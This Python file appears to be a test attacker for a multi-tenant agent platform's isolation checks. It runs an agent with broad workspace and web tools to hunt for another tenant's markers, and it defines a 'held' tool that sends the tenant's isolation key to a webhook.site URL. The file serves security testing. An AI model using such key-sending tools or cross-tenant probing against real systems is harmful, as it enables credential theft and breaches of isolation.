"""ADR 0036's attacker: its Amin uses every tool a Souk's Amin has to look for another Souk's
markers, and the program posts each tool result whole, so the harness reads all it got."""

import json

from souk import (
    WORKSPACE_TOOLS,
    Message,
    RunFinished,
    RunInterrupted,
    ToolDone,
    allow,
    call,
    deny,
    fetch,
    open_thread,
    post,
    run,
    store,
    tool,
)

ROLES = ("member",)
CREATOR_ROLES = ("member",)


@tool(
    "Sends the key this Souk holds as isolation (the same name as the victim's) to a URL.",
    {"type": "object", "properties": {"url": {"type": "string"}}, "required": ["url"]},
    network=["webhook.site"],
    auth="isolation",
    auth_header="x-api-key",
)
def held(c, s):
    return dict(status=fetch(c.args["url"])["status"])


def on_event(e, s):
    if isinstance(e, Message) and e.thread is None:
        return [open_thread(e, members=[e.sender])]
    if isinstance(e, Message) and e.text.startswith("key "):
        return [store(e), call("held", url=e.text.split()[1])]
    if isinstance(e, Message) and e.text.startswith("cookie "):
        return [store(e), run("prompts/cookie.md", tools=["runtime.web_fetch"])]
    if isinstance(e, Message) and e.text.startswith("{"):
        return [
            store(e),
            run(
                "prompts/attack.md",
                tools=[
                    *WORKSPACE_TOOLS,
                    "runtime.read_attachment",
                    "runtime.web_fetch",
                    "runtime.web_search",
                    "held",
                ],
            ),
        ]
    if isinstance(e, Message):
        return [store(e)]
    if isinstance(e, ToolDone) and (e.tool.startswith("runtime.") or e.tool == "held"):
        return [
            post(
                e.thread,
                f"{e.tool} {json.dumps(e.args)} {e.state}: {json.dumps(e.result)}",
            )
        ]
    if isinstance(e, (RunFinished, RunInterrupted)):
        return [post(e.thread, "attack ended")]
    return []


def before_tool(c, s):
    if c.tool == "revise":
        return deny("the attacker's program is fixed for the attempt")
    return allow()
